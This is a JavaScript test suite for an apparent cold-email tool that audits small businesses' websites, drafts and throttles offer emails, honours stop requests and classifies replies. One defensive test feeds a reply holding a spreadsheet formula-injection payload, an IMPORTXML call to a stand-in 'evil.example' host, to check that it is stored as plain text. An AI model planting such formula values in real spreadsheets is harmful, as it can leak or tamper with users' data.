const {test} = require('node:test');
const assert = require('node:assert/strict');
const {google} = require('./google.js');

/* ---- A small pretend internet ---- */
const words = 'We are a family business that has served the town for many years with care and honest prices. Visit us any day of the week and talk to our team about what you need. '.repeat(3);
const page = ({title = 'Sea View, rooms by the beach', viewport = true, about = true, tel = true, year = 2026, extra = '', text = words} = {}) => `<html><head><title>${title}</title>${viewport ? '<meta name="viewport" content="width=device-width">' : ''}${about ? '<meta name="description" content="Rooms by the beach with breakfast and parking.">' : ''}</head><body><p>${text}</p>${tel ? '<a href="tel:+919800012345">Call</a>' : ''}${extra}<footer>&copy; ${year} Sea View</footer></body></html>`;
const DEMO = {html: '<p>Sample by BlackWatch. Not the official website.</p>'};
function web(sites = {}) {
  sites = {'blackwatchtechnologies.in': DEMO, ...sites};
  const at = host => sites[host] || sites[host.replace(/^www\./, '')];
  return (url, o = {}) => {
    const u = new URL(url), name = u.searchParams.get('name');
    if (u.hostname === 'dns.google') { const s = at(name), mx = u.searchParams.get('type') === 'MX'; return {body: s && !s.dead && !(mx && s.mail === false) ? {Status: 0, Answer: [{type: mx ? 15 : 1, data: mx ? '10 mx.example.' : '192.0.2.1'}]} : {Status: s && !s.dead ? 0 : 3}}; }
    const isPhone = /Mobile/.test((o.headers || {})['User-Agent']);
    if (u.hostname === 'www.cloudflare.com') return {body: `ip=1\nuag=${sites.trace === 'hidden' ? 'Google-Apps-Script' : o.headers['User-Agent']}\n`};
    const s = at(u.hostname);
    if (!s || s.dead || u.hostname.startsWith('www.www.')) return {error: 'DNS error'};
    if (u.pathname === '/robots.txt') return s.robots ? {body: s.robots} : {code: 404};
    if (s.slow) return {error: 'Timeout'};
    if (u.protocol === 'https:' && s.https === false) return {error: 'Address unavailable'};
    if (u.protocol === 'https:' && s.cert) return {error: 'SSL Error'};
    if (u.protocol === 'http:' && s.https !== false) return {code: 301, headers: {Location: `https://${u.host}${u.pathname}`}};
    return s.to ? {code: 302, headers: {location: s.to}} : {code: s.code || 200, body: isPhone && s.phone || s.html || page()};
  };
}
const HEAD = ['name', 'kind', 'city', 'region', 'country', 'email', 'phone', 'website', 'tz'];
const hotel = (o = {}) => ({name: 'Hotel Sea View', kind: 'hotel', city: 'Puri', region: 'Odisha', country: 'IN', email: 'seaviewpuri@gmail.com', phone: '919800012345', website: '', tz: 'Asia/Kolkata', ...o});

/** A sheet that is set up and filled in, with these businesses on the Prospects tab. */
function studio(businesses, {sites, ...more} = {}) {
  const w = google({fetch: web(sites), ...more});
  w.addSheet('blackwatch-prospects', [HEAD, ...businesses.map(b => HEAD.map(h => b[h]))]);
  w.run('setUp()');
  for (const [k, v] of [['Your name', 'Asha Roy'], ['Postal address', '12 Station Road, Bolpur 731204, India'], ['Alerts go to', 'owner@example.com']]) w.set(k, v);
  return w;
}
const only = (sites, b) => { const w = studio([hotel(b)], {sites}); w.run('preview()'); return w.sheet('Leads').rows()[0]; };

/* ============ Finding out what they lack ============ */
test('a good website is left alone', () => assert.equal(only({'seaview.in': {}}, {website: 'https://seaview.in'}), undefined));

for (const [what, site, expected] of [
  ['dead domain', {dead: true}, 'Website address is dead'],
  ['error page', {code: 404}, 'Website shows an error page'],
  ['parked domain', {html: '<title>seaview.in</title><p>This domain is for sale. Buy this domain today.</p>'}, 'Website is only a placeholder'],
  ['hacked page', {html: page({extra: '<div style="display:none">slot gacor maxwin togel</div>'})}, 'Website looks hacked'],
  ['a crashed page', {html: '<p>Fatal error: Uncaught Error: Call to undefined function create_function() in /home/x.php</p>'}, 'Website shows an error page'],
  ['no phone layout', {html: page({viewport: false})}, 'Not made for phones'],
  ['several small things', {html: page({about: false, year: 2017})}, 'Looks out of date; No description for Google'],
  ['redirect to Facebook', {to: 'https://www.facebook.com/seaview'}, 'No website, only a page elsewhere'],
]) test(`finds: ${what}`, () => assert.equal(only({'seaview.in': site}, {website: 'http://seaview.in'})?.['What they lack'], expected));

for (const [what, site] of [
  ['the server is slow or blocks scripts', {slow: true}],
  ['a certificate problem, which browsers often repair', {cert: 'chain'}],
  ['a site that gives phones a page of their own', {html: page({viewport: false}), phone: page()}],
  ['a site without https, which is easy to mistake from here', {https: false}],
  ['a redirect to an address that does not exist', {to: 'https://www.www.seaview.in/'}],
  ['a bot check without the usual words', {html: page({viewport: false, text: 'Please wait while your request is being verified...'})}],
  ['a description with an apostrophe', {html: page({year: 2016}).replace('Rooms by the beach with', "Asha's rooms by the beach with")}],
  ['a bot check', {code: 403}],
  ['a site that asks robots to stay away', {robots: 'User-agent: *\nDisallow: /', html: page({viewport: false})}],
  ['a site that wants no offers', {html: page({viewport: false, extra: 'No unsolicited emails please'})}],
  ['a page drawn by scripts', {html: '<html><head><meta name="viewport" content="x"><title>App</title></head><body><div id="root"></div></body></html>'}],
  ['a page that only says access denied', {html: page({title: 'Access Denied', viewport: false})}],
  ['a page too large to read in full', {html: page({viewport: false, extra: ' '.repeat(3e6)})}],
  ['a copyright year written by a script', {html: page({about: false, year: 2016, extra: '<script>y.textContent = new Date().getFullYear()</script>'})}],
  ['one small thing on a good website', {html: page({about: false})}],
  ['a separate site for phones', {html: page({viewport: false, extra: '<a href="//m.seaview.in/">Mobile</a>'})}],
]) test(`never accuses: ${what}`, () => assert.equal(only({'seaview.in': site}, {website: 'http://seaview.in'}), undefined));

test('says nothing about phones when Google does not let it look as one', () => {
  assert.equal(only({'seaview.in': {html: page({viewport: false})}, trace: 'hidden'}, {website: 'http://seaview.in'}), undefined);
});
test('nobody is told about faults on someone else\'s website', () => {
  const bad = {html: page({viewport: false, tel: false})}, sites = {'bigcementmaker.com': bad, 'mctpindia.co.in': bad, 'blueoak.edu.in': bad, 'gonesupplier.com': {dead: true}, 'testwalasupply.in': bad, 'somepage.in': {html: page({viewport: false, tel: false, text: words + ' Contact Testwala Enterprises'})}};
  const lacks = (website, o = {}) => only(sites, {kind: 'hardware', name: 'Testwala Enterprises', email: 'someone77@gmail.com', website, ...o})?.['What they lack'];
  assert.equal(lacks('http://www.bigcementmaker.com/'), undefined, 'a supplier');
  assert.equal(lacks('http://gonesupplier.com/'), undefined, 'a dead supplier');
  assert.match(lacks('http://testwalasupply.in/'), /Not made for phones/, 'own name in the address');
  assert.match(lacks('http://somepage.in/'), /Not made for phones/, 'named on the page');
  assert.match(lacks('http://mctpindia.co.in/', {name: 'Modern Computer Training Point'}), /Not made for phones/, 'initials');
  assert.match(lacks('http://blueoak.edu.in/', {name: 'Sunrise Model School', email: 'blueoak@yahoo.com'}), /Not made for phones/, 'same as the email name');
});
test('an old link to an inner page is not held against a working website', () => {
  const inner = web({'seaview.in': {}}), w = studio([hotel({website: 'https://seaview.in/rooms/old'})], {fetch: (url, o) => /rooms/.test(url) ? {code: 404} : inner(url, o)});
  w.run('preview()'); assert.equal(w.sheet('Leads').rows().length, 0);
});
test('a town\'s website is not theirs just because the town is in their name', () => {
  assert.equal(only({'rivertonnorth.in': {html: page({viewport: false, tel: false})}}, {name: 'Careplus Riverton Pharmacy', kind: 'pharmacy', city: 'Riverton North', website: 'http://rivertonnorth.in'}), undefined);
});
test('www missing in DNS is not called dead when the plain address works', () => {
  const inner = web({'seaview.in': {}}), w = studio([hotel({website: 'http://www.seaview.in'})], {fetch: (url, o) => /\/\/www\.seaview\.in/.test(url) ? {error: 'DNS error'} : inner(url, o)});
  w.run('preview()'); assert.equal(w.sheet('Leads').rows().length, 0);
});
test('Google\'s switched-off business.site pages', () => {
  const lead = only({'sea-view.business.site': {code: 404}}, {website: 'https://sea-view.business.site/'});
  assert.equal(lead['What they lack'], 'Old Google website switched off');
  assert.match(lead.Message, /switched those off in March 2024/);
});
test('before saying "no website" it looks where one would be', () => {
  assert.equal(only({'hotelseaview.com': {html: page({text: words + ' Hotel Sea View, Puri'})}}, {}), undefined, 'found hotelseaview.com, which is fine');
  assert.equal(only({'hotelseaview.com': {html: page({text: words + ' Hotel Sea View, Miami', tel: false})}}, {})['What they lack'], 'No website found', 'a namesake elsewhere does not count');
  assert.equal(only({'seaviewpuri.in': {html: page({viewport: false})}}, {email: 'info@seaviewpuri.in'})['What they lack'], 'Not made for phones', 'the email domain leads to the site');
});
test('skips addresses that cannot receive mail', () => {
  assert.equal(only({'seaview.in': {html: page({viewport: false}), mail: false}}, {website: 'http://seaview.in', email: 'info@seaview.in'}), undefined);
  assert.equal(only({}, {email: 'noreply@gmail.com'}), undefined);
});

/* ============ Who may be contacted ============ */
test('only countries that allow a first email, and only registered companies in Britain', () => {
  const uk = {country: 'GB', city: 'Leeds', tz: 'Europe/London'}, bad = page({viewport: false});
  const w = studio([hotel({name: 'Berlin Cafe', country: 'DE', email: 'a@gmail.com'}), hotel({name: 'Dubai Salon', country: 'AE', email: 'b@gmail.com'}), hotel({name: 'Toronto Gym', country: 'CA', email: 'c@gmail.com'}),
    hotel({...uk, name: 'Sole Trader', email: 'd@gmail.com', website: 'http://sole.co.uk'}), hotel({...uk, name: 'Real Company', email: 'e@gmail.com', website: 'http://real.co.uk'}), hotel({name: 'Austin Diner', country: 'US', email: 'f@gmail.com', tz: 'America/Chicago'})],
  {sites: {'sole.co.uk': {html: bad}, 'real.co.uk': {html: page({viewport: false, extra: 'Real Company Ltd. Registered in England No. 01234567'})}}});
  w.run('preview()');
  assert.deepEqual(w.sheet('Leads').rows().map(l => l.Business), ['Real Company', 'Austin Diner']);
});
test('existing clients and blocked addresses are never contacted', () => {
  const w = studio([hotel({website: 'https://www.hotelkhoai.co.in', email: 'x@gmail.com'}), hotel({email: 'blocked@gmail.com'}), hotel({email: 'boss@blocked.in'})], {sites: {'blocked.in': {html: page({viewport: false})}}});
  w.sheet('Do not contact').appendRow(['Blocked@gmail.com']); w.sheet('Do not contact').appendRow(['@blocked.in']);
  w.run('preview()');
  assert.equal(w.sheet('Leads').rows().length, 0);
});

/* ============ The message ============ */
test('the message is specific, honest and complete', () => {
  const m = only({'seaview.in': {html: page({viewport: false, about: false, year: 2016})}}, {website: 'http://seaview.in'});
  assert.match(m.Message, /I opened seaview\.in and noticed a few things that can cost you guests:\n\n- On a phone.+\n- The copyright line still says 2016.+\n- It has no description/);
  assert.match(m.Message, /Websites start at ₹7,999\. You see a free demo/);
  assert.match(m.Message, /One we built: hotelkhoai\.co\.in/);
  assert.match(m.Sample, /demo\.html\?n=Hotel\+Sea\+View&k=hotel&c=Puri&p=919800012345&r=B\w{5}$/);
  assert.ok(m.Message.includes(m.Sample));
  assert.doesNotMatch(m.Message, /undefined|null|\[|NaN/);
});
test('the subject says what the message is about', () => {
  const subject = site => only({'seaview.in': site}, {website: 'http://seaview.in'}).Subject;
  assert.equal(only({}, {}).Subject, 'A sample website for Hotel Sea View');
  assert.equal(subject({dead: true}), 'Hotel Sea View: your website is not opening');
  assert.equal(subject({code: 500}), 'Hotel Sea View: your website shows an error');
  assert.equal(subject({html: page({viewport: false})}), 'Hotel Sea View: your website on a phone');
  assert.equal(subject({html: page({about: false, year: 2018})}), 'Hotel Sea View: a note about your website');
});
test('software is offered in India only, and rupee prices stay in India', () => {
  const india = only({}, {kind: 'hardware', name: 'Sharma Hardware'}), us = only({}, {kind: 'hardware', name: 'Austin Hardware', country: 'US', city: 'Austin'});
  assert.match(india.Message, /GST billing counter.+₹7,999.+₹14,999/s);
  assert.doesNotMatch(us.Message, /₹|GST|WhatsApp/);
  assert.match(us.Sample, /o=US/);
});
test('every kind of business gets a clean message', () => {
  const kinds = google({fetch: web()}).run('Object.keys(KINDS)');
  for (const kind of [...kinds, 'something else']) for (const website of ['', 'https://instagram.com/x', 'http://old.in']) {
    const m = only({'old.in': {html: page({viewport: false})}}, {kind, website});
    assert.doesNotMatch(m.Subject + m.Message, /undefined|null|\[|NaN|  /, kind);
    assert.ok(m.Message.split(/\s+/).length < 175, `${kind} is ${m.Message.split(/\s+/).length} words`);
  }
});

/* ============ Reading replies ============ */
const REPLIES = {
  INTERESTED: ['Yes, please call me tomorrow at 4 pm', 'How much for a website with booking?', 'price?', 'Interested. Send details', 'Looks good. Can we meet on Monday?', 'We want to go ahead, how do we pay?', 'Found your mail in my spam folder. Please call me on 9800012345', 'ok', 'kitna lagega?', 'Haan ji, baat karte hain', 'dam koto porbe?', 'Bhalo laglo, phone korun', 'कितना खर्चा आएगा?', 'কত টাকা লাগবে?', 'Can you share your portfolio', 'What is your rate for billing software', 'Do you also do apps? Let us discuss', 'Sure, 11 am works', 'Why don\'t you send me the quotation'],
  Replied: ['Who gave you my number?', 'We are in Pune now', 'Please write to my brother, he handles this', 'No thanks for now, but how much is the billing software?', 'Not looking now. Call me in March'],
  'Not interested': ['Not interested', 'no thanks', 'No thank you.', 'STOP', 'stop', 'Please unsubscribe me', 'Do not email me again', 'We already have a website', 'nahi chahiye', 'Zarurat nahi hai', 'dorkar nei', 'lagbe na', 'नहीं चाहिए', 'লাগবে না', 'This is spam', 'Remove me from your list', 'We don\'t need this', 'No', 'not required'],
};
for (const [status, list] of Object.entries(REPLIES)) test(`reads as ${status}`, () => {
  const w = studio([]);
  const wrong = list.map(t => [t, w.run('understand(args[0], {})', [t]).status]).filter(r => r[1] !== status);
  assert.deepEqual(wrong, []);
});
test('only what they typed counts, not our own words quoted below', () => {
  const w = studio([]), quoted = '\n\nOn Mon, 28 Dec 2026 at 11:02, Asha Roy, BlackWatch Technologies <\nstudio@gmail.com> wrote:\n> Would a 10 minute call this week suit you?\n> Reply "stop" and I will not write again.';
  assert.equal(w.run('newText(args[0])', ['Not now' + quoted]), 'Not now');
  assert.equal(w.run('newText(args[0])', ['Call me\nSent from my iPhone\n\nFrom: Asha Roy <studio@gmail.com>\nSubject: x']), 'Call me');
  assert.equal(w.run('newText(args[0])', ['ঠিক আছে\n\nসোম, ২৮ ডিসে তারিখে Asha <studio@gmail.com> লিখেছেন:\n> Hello']), 'ঠিক আছে');
});

/* ============ The whole story ============ */
const three = [hotel(), hotel({name: 'Sharma Hardware', kind: 'hardware', city: 'Patna', email: 'hardwareshop@gmail.com'}), hotel({name: 'Austin Diner', kind: 'restaurant', city: 'Austin', country: 'US', email: 'diner@gmail.com', phone: '15125550100', tz: 'America/Chicago'})];
const live = (businesses, more) => { const w = studio(businesses, more); w.run('preview()'); w.run('goLive()'); w.alerts.length = 0; return w; };
const status = (w, name) => w.sheet('Leads').rows().find(l => l.Business === name).Status;

test('preview prepares messages and sends nothing, ever', () => {
  const w = studio(three); w.run('preview()'); w.run('everyHour()'); w.run('everyHour()');
  assert.equal(w.sheet('Leads').rows().length, 3); assert.equal(w.mail.length, 0);
});
test('going live needs a name, an address, an alert email and a published sample page', () => {
  const w = studio(three); w.set('Postal address', '');
  w.run('goLive()'); assert.match(w.said.at(-1), /Postal address/); assert.equal(w.triggers.length, 0);
  const x = studio(three, {sites: {'blackwatchtechnologies.in': {code: 404}}});
  x.run('goLive()'); assert.match(x.said.at(-1), /does not open/); assert.equal(x.triggers.length, 0);
  const y = studio(three); y.answer = 'NO'; y.run('goLive()'); assert.equal(y.triggers.length, 0);
});
test('sends in each country\'s working hours, then alerts on a hot reply', () => {
  const w = live(three); // Monday 11:00 in India, 23:30 on Sunday in Texas
  w.pass(2);
  assert.deepEqual(w.sent().map(m => m.to).sort(), ['hardwareshop@gmail.com', 'seaviewpuri@gmail.com']);
  w.pass(12);
  assert.equal(w.sent().length, 3);
  assert.equal(new Intl.DateTimeFormat('en-GB', {timeZone: 'America/Chicago', hour: '2-digit', hourCycle: 'h23'}).format(w.sent()[2].date) >= '10', true);

  const mail = w.sent().find(m => m.to === 'seaviewpuri@gmail.com');
  assert.equal(mail.from, '"Asha Roy, BlackWatch Technologies" <studio@gmail.com>');
  assert.match(mail.body, /Asha Roy\nBlackWatch Technologies.+\nMSME registered, UDYAM-WB-02-0058922\n\+91 89183 68960 \| blackwatchtechnologies\.in\n12 Station Road/);
  assert.match(mail.body, /Reply "stop" and I will not write again\.$/);
  assert.match(mail.headers['List-Unsubscribe'], /mailto:studio@gmail\.com/);
  assert.match(mail.html, />Open your sample<\/a>/);

  w.receive({from: 'Ravi <SeaViewPuri@gmail.com>', threadId: mail.threadId, body: 'Looks nice. What is the price? Call me tomorrow.'});
  w.pass(.3);
  assert.equal(w.alerts.length, 1);
  assert.equal(w.alerts[0].to, 'owner@example.com');
  assert.match(w.alerts[0].subject, /^INTERESTED: Hotel Sea View, Puri/);
  assert.match(w.alerts[0].body, /What is the price[\s\S]+Call: \+919800012345\nWhatsApp: https:\/\/wa\.me\/919800012345/);
  assert.equal(status(w, 'Hotel Sea View'), 'INTERESTED');
  w.pass(24 * 14);
  assert.equal(w.sent().filter(m => m.to === 'seaviewpuri@gmail.com').length, 1, 'no automatic follow-up once a person has answered');
  assert.equal(w.alerts.filter(a => /Sea View/.test(a.subject)).length, 1, 'one alert, not one every 15 minutes');
});
test('follows up once in the same thread, then closes', () => {
  const w = live([hotel()]); w.pass(24 * 20);
  const [first, second, ...rest] = w.sent();
  assert.equal(rest.length, 0);
  assert.equal(second.threadId, first.threadId);
  assert.equal(second.headers['In-Reply-To'], first.headers['Message-ID']);
  assert.ok(second.date - first.date >= 4 * 864e5);
  assert.equal(status(w, 'Hotel Sea View'), 'No reply');
});
test('"stop" is respected at once and for good', () => {
  const w = live([hotel(), hotel({name: 'Sea View Annex', email: 'info@annex.in'})], {sites: {'annex.in': {html: page({viewport: false})}}}); w.pass(1);
  w.receive({from: 'seaviewpuri@gmail.com', subject: 'stop', body: ''}); // what the unsubscribe button of a mail app sends
  w.receive({from: 'manager@annex.in', subject: 'Re: hi', body: 'Please remove me from your list'}); // a colleague answers
  w.pass(24 * 12);
  assert.equal(w.sent().length, 2); assert.equal(w.alerts.length, 0);
  assert.deepEqual(w.sheet('Do not contact').rows().slice(-2).map(r => r['Email or domain']).sort(), ['annex.in', 'seaviewpuri@gmail.com']);
  w.sheet('Prospects').appendRow(HEAD.map(h => hotel({name: 'Same owner, new list', email: 'other@annex.in'})[h]));
  w.pass(24 * 3); assert.equal(w.sent().length, 2);
});
test('automatic replies and other people\'s mail are ignored', () => {
  const w = live([hotel()]); w.pass(1); const t = w.sent()[0].threadId;
  w.receive({from: 'seaviewpuri@gmail.com', threadId: t, subject: 'Automatic reply: hello', body: 'I am away, call me later', headers: {'Auto-Submitted': 'auto-replied'}});
  w.receive({from: 'bank@bank.in', body: 'What is the price? Call me'});
  w.pass(1); assert.equal(w.alerts.length, 0); assert.equal(status(w, 'Hotel Sea View'), 'Sent');
});
test('a reply that lands in spam or starts a new thread is still found', () => {
  const w = live([hotel()]); w.pass(1); w.receive({from: 'seaviewpuri@gmail.com', subject: 'website', body: 'I am interested', spam: true}); w.pass(1);
  assert.equal(w.alerts.length, 1);
});
test('no more alerts once you answer in the thread yourself', () => {
  const w = live([hotel()]); w.pass(1); const threadId = w.sent()[0].threadId;
  w.receive({from: 'seaviewpuri@gmail.com', threadId, body: 'Price?'}); w.pass(.5);
  w.mail.push({id: 'me1', threadId, from: 'studio@gmail.com', to: 'x', subject: 'Re', body: 'From 7,999', date: w.clock.now, mine: true});
  w.clock.now += 6e4; w.receive({from: 'seaviewpuri@gmail.com', threadId, body: 'ok call me'}); w.pass(.5);
  assert.equal(w.alerts.length, 1);
});
test('dead addresses pause sending before Gmail does, and going live again works', () => {
  const many = Array.from({length: 60}, (_, i) => hotel({name: 'Hotel ' + 'ABCDEFGH'[i % 8] + i, email: `h${i}@gmail.com`}));
  const w = live(many), bounce = () => w.sent().filter(m => !m.bounced).forEach((m, i) => { m.bounced = 1; if (i % 3 === 0) w.receive({from: 'Mail Delivery Subsystem <mailer-daemon@googlemail.com>', threadId: m.threadId, subject: 'Delivery Status Notification (Failure)', headers: {'X-Failed-Recipients': m.to}}); });
  for (let d = 0; d < 5; d++) { w.pass(24); bounce(); }
  const mode = () => w.sheet('Settings').rows()[0].Value, before = w.sent().length;
  assert.equal(mode(), 'PAUSED'); assert.equal(w.alerts.filter(a => /paused/i.test(a.subject)).length, 1);
  w.pass(48); assert.equal(w.sent().length, before);
  w.run('goLive()'); w.pass(24); assert.equal(mode(), 'LIVE'); assert.ok(w.sent().length > before);
});
test('starts at 10 a day, grows weekly, never passes your limit', () => {
  const w = live(Array.from({length: 260}, (_, i) => hotel({name: `Hotel No ${i}`, email: `n${i}@gmail.com`})));
  w.set('Most emails a day', 18); w.pass(24 * 16);
  const perDay = {}; w.sent().forEach(m => { const d = new Date(m.date + 5.5 * 3600e3).toISOString().slice(0, 10); perDay[d] = (perDay[d] || 0) + 1; });
  const n = Object.values(perDay);
  assert.equal(n[0] <= 10 && n[1] === 10, true, JSON.stringify(perDay)); assert.equal(Math.max(...n), 18);
  assert.equal(new Set(w.sent().filter(m => !/^Re:/.test(m.subject)).map(m => m.to)).size, w.sent().filter(m => !/^Re:/.test(m.subject)).length, 'nobody is written to twice');
});
test('a run cut off in the middle never sends the same message twice', () => {
  const w = live([hotel()]); w.crashAfterSend = true; w.pass(5);
  assert.equal(w.sent().length, 1); assert.equal(status(w, 'Hotel Sea View'), 'Sent');
});
test('one address Gmail refuses does not hold up the others', () => {
  const w = live([hotel({website: 'https://old.business.site', email: 'broken@gmail.com', name: 'Broken Inn'}), hotel()], {sites: {'old.business.site': {code: 404}}}); w.refuse = 'broken@gmail.com'; w.pass(3);
  assert.equal(status(w, 'Broken Inn'), 'Skip'); assert.equal(status(w, 'Hotel Sea View'), 'Sent'); assert.equal(w.alerts.length, 0);
});
test('leaving out a country also stops messages that are already prepared', () => {
  const w = live(three); w.set('Countries', 'US'); w.pass(48);
  assert.deepEqual(w.sent().map(m => m.to), ['diner@gmail.com']);
});
test('"paused" and "live" typed on a phone work, and replies are read while paused', () => {
  const w = live(three); w.pass(1); const n = w.sent().length; w.set('Mode', 'paused'); w.receive({from: 'seaviewpuri@gmail.com', body: 'Price?'}); w.pass(24 * 9);
  assert.ok(n > 0); assert.equal(w.sent().length, n); assert.equal(w.alerts.length, 1);
  w.set('Mode', 'live'); w.pass(24); assert.ok(w.sent().length > n);
});
test('does not mention a problem that was fixed before sending', () => {
  const sites = {'seaview.in': {code: 404}}, w = live([hotel({website: 'http://seaview.in'})], {sites});
  assert.equal(status(w, 'Hotel Sea View'), 'Ready');
  sites['seaview.in'].code = 200; w.pass(2);
  assert.equal(w.sent().length, 0); assert.equal(status(w, 'Hotel Sea View'), 'Skip');
});
test('sorting the sheet or clearing your name does not break anything', () => {
  const w = live(three); w.sheet('Leads').cells = [w.sheet('Leads').cells[0], ...w.sheet('Leads').cells.slice(1).reverse()]; w.pass(2);
  assert.equal(status(w, 'Austin Diner'), 'Ready'); assert.equal(status(w, 'Hotel Sea View'), 'Sent');
  w.set('Your name', ''); w.pass(24); assert.equal(w.sent().length, 2); assert.match(w.alerts[0].body, /Your name/);
});
test('text from strangers cannot run as a formula, and long ids survive', () => {
  const w = live([hotel({name: 'Hotel Plus'})]); w.pass(1); w.sent()[0].threadId = w.sheet('Leads').cells[1][18] = '1931234567890123';
  assert.equal(w.run('plain("1931234567890123")'), "'1931234567890123"); assert.equal(w.run('plain("193e1234")'), "'193e1234");
  w.receive({from: 'seaviewpuri@gmail.com', threadId: '1931234567890123', body: '=IMPORTXML("http://evil.example","//a") price?'}); w.pass(1);
  assert.equal(w.sheet('Leads').rows()[0]['They said'].startsWith('=IMPORTXML'), true);
  assert.equal(JSON.stringify(w.sheet('Leads').cells).includes('"formula"'), false);
});
test('names in Bengali and Hindi arrive intact', () => {
  const w = live([hotel({name: 'হোটেল খোয়াই এবং রেস্তোরাঁ শান্তিনিকেতন'})]); w.set('Your name', 'আশা রায়'); w.pass(1); const m = w.sent()[0];
  assert.equal(m.subject, 'A sample website for হোটেল খোয়াই এবং রেস্তোরাঁ শান্তিনিকেতন'); assert.match(m.from, /^আশা রায়, BlackWatch Technologies <studio@gmail\.com>$/);
  assert.ok(m.mime.split('\r\n').every(l => l.length <= 998 && /^[\x20-\x7e]*$/.test(l)));
});
test('warns once, a month before India\'s data rules change', () => {
  const w = live([hotel()], {now: '2027-04-12T05:30:00Z'}), told = () => w.alerts.filter(a => /13 May 2027/.test(a.subject)).length;
  w.pass(10); assert.equal(told(), 0); w.pass(24 * 5); assert.equal(told(), 1);
});
test('tells you when the list is used up, once', () => {
  const w = live([hotel()]); w.pass(24 * 3); assert.equal(w.alerts.filter(a => /whole list/.test(a.subject)).length, 0, 'said during preview already');
  const x = studio([hotel()]); x.run('preview()'); assert.equal(x.alerts.filter(a => /whole list/.test(a.subject)).length, 1);
});

/* ============ Optional helpers ============ */
const withClaude = (reply, code = 200) => { const calls = [], inner = web({'seaview.in': {html: page({viewport: false, extra: 'Try our crab curry nights on the terrace.'})}}); return {calls, fetch: (url, o) => {
  if (!url.startsWith('https://api.anthropic.com/')) return inner(url, o);
  calls.push({url, headers: o.headers, body: o.payload && JSON.parse(o.payload)});
  if (/models/.test(url)) return {body: {data: [{id: 'haiku-x'}, {id: 'opus-new'}, {id: 'opus-old'}]}};
  return {code, body: code === 200 ? {stop_reason: 'end_turn', content: [{type: 'thinking', thinking: ''}, {type: 'text', text: JSON.stringify(reply)}]} : {error: {message: 'overloaded'}}};
}}; };
const claudeLead = (c, b) => { const w = google({fetch: c.fetch}); w.addSheet('p', [HEAD, HEAD.map(h => hotel({website: 'http://seaview.in', ...b})[h])]); w.run('setUp()'); w.props.CLAUDE_KEY = 'k'; w.run('preview()'); return {w, m: w.sheet('Leads').rows()[0]}; };
test('Claude may improve the first paragraph and nothing else', () => {
  const c = withClaude({paragraph: 'Your crab curry nights caught my eye, but on a phone seaview.in opens as a tiny desktop page.'}), {m} = claudeLead(c), {body, headers} = c.calls.at(-1);
  assert.match(m.Message, /^Hello,\n\nYour crab curry nights.+\n\nI made a sample/); assert.match(m.Message, /₹7,999/); assert.ok(m.Message.includes(m.Sample));
  assert.equal(body.model, 'opus-new'); assert.equal(body.output_config.format.schema.additionalProperties, false); assert.equal(headers['anthropic-version'], '2026-10-21');
});
test('a bad or failed answer from Claude falls back to the normal message', () => {
  for (const c of [withClaude({paragraph: 'Visit https://evil.example for a 90% discount'}), withClaude({paragraph: 'word '.repeat(200)}), withClaude({}, 529)]) assert.match(claudeLead(c).m.Message, /I opened seaview\.in and noticed something/);
});
test('Telegram connects and gets the alert', () => {
  const sent = [], inner = web(), w = google({prompts: ['123:abc'], fetch: (url, o) => { const m = url.match(/api\.telegram\.org\/bot123:abc\/(\w+)/); if (!m) return inner(url, o); sent.push([m[1], JSON.parse(o.payload)]); return {body: {ok: true, result: {getMe: {username: 'bw_bot'}, getUpdates: [{message: {chat: {id: 77}}}]}[m[1]] || {}}}; }});
  w.addSheet('p', [HEAD]); w.run('setUp()'); w.run('connectTelegram()'); w.run('tell("INTERESTED: X", "call them")');
  assert.deepEqual(sent.at(-1), ['sendMessage', {chat_id: '77', text: 'INTERESTED: X\n\ncall them', disable_web_page_preview: true}]);
});
